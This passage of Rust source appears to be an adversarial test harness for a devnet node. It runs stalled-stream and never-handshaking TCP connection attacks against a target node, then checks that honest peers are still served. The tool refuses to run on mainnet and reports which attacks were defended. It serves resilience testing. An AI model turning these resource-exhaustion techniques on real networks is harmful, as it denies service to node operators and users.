            rt.spawn(raw::attack(addr.clone(), id, "/6529/validator/1/sync/grants", raw::Payload::LengthOnly, 4, hold))
        })
        .collect();
    // Meanwhile an honest peer asks the target for certificates.
    std::thread::sleep(Duration::from_secs(4));
    let liar = Arc::new(Liar { junk: vec![], asked: AtomicU64::new(0) });
    let honest = peer(d, "h6-honest", &[target], liar);
    let t0 = Instant::now();
    let q = SyncRequest::Objects(node_api::sync::ObjectQuery::Certificates(d.today().saturating_sub(1)));
    let answer = honest.peers().first().map(|p| honest.request(p, &q, Duration::from_secs(20)));
    let took = t0.elapsed();
    let ok = matches!(answer, Some(Ok(SyncAnswer::Objects(_))));
    let mut closed = 0;
    for h in attackers {
        if let Ok((_, c, _)) = rt.block_on(h) {
            closed += usize::from(c);
        }
    }
    out.push(Outcome {
        id: "H6",
        attack: "24 peers send only length prefixes on 96 sync streams",
        target: target.into(),
        defended: ok && d.answers(target),
        observed: format!(
            "an honest sync request during the stall answered: {ok} in {} ms ({answer:?}); the target closed {closed} of 24 \
             stalling connections; {}",
            took.as_millis(),
            d.responsive(target)
        )
        .chars()
        .take(600)
        .collect(),
    });
    honest.shutdown();
}

fn m6(d: &Devnet, a: &Args, out: &mut Vec<Outcome>) {
    let target = a.target.as_str();
    let port = d.port(target);
    say("M6", "64 TCP connections that never handshake");
    let mut held = Vec::new();
    for _ in 0..64 {
        if let Ok(s) = std::net::TcpStream::connect(("127.0.0.1", port)) {
            held.push(s);
        }
    }
    std::thread::sleep(Duration::from_secs(3));
    let liar = Arc::new(Liar { junk: vec![], asked: AtomicU64::new(0) });
    let t0 = Instant::now();
    let honest = peer(d, "m6-honest", &[target], liar);
    let connected = !honest.peers().is_empty();
    let took = t0.elapsed();
    let mut still_open = 0;
    for s in &mut held {
        s.set_read_timeout(Some(Duration::from_millis(50))).ok();
        let mut b = [0u8; 1];
        if !matches!(s.read(&mut b), Ok(0)) {
            still_open += 1;
        }
    }
    out.push(Outcome {
        id: "M6",
        attack: "64 stalled handshakes",
        target: target.into(),
        defended: connected && d.answers(target),
        observed: format!(
            "{} stalled connections opened, {still_open} still open after the honest peer connected; an honest peer \
             connected: {connected} in {} ms; {}",
            held.len(),
            took.as_millis(),
            d.responsive(target)
        ),
    });
    honest.shutdown();
}

fn main() {
    let a = args();
    let text = std::fs::read_to_string(&a.genesis).expect("genesis");
    let g = DevnetGenesis::parse(&text).expect("a devnet genesis");
    let net = g.network().expect("network");
    assert!(!net.is_mainnet_id(), "devnets only");
    let clock: Arc<dyn Clock> = Arc::new(g.clock().expect("clock"));
    let dir = a.genesis.parent().map(Path::to_path_buf).unwrap_or_default();
    let d = Devnet { dir, g, net, clock };
    say("all", format!("devnet {} at cycle {}, target {}", d.g.name, d.today(), a.target));
    let mut out: Vec<Outcome> = Vec::new();
    // Valid protocol messages first (a peer that floods is banned later).
    h3_m3_m4(&d, &a, &mut out);
    h2(&d, &a, &mut out);
    h4(&d, &a, &mut out);
    c1(&d, &a, &mut out);
    h6(&d, &a, &mut out);
    m6(&d, &a, &mut out);
    let mut by: BTreeMap<&str, bool> = BTreeMap::new();
    for o in &out {
        report(o);
        by.insert(o.id, o.defended);
    }
    let all = by.values().all(|x| *x);
    println!("SUMMARY {} attacks, {} defended", by.len(), by.values().filter(|x| **x).count());
    std::process::exit(if all { 0 } else { 1 });
}
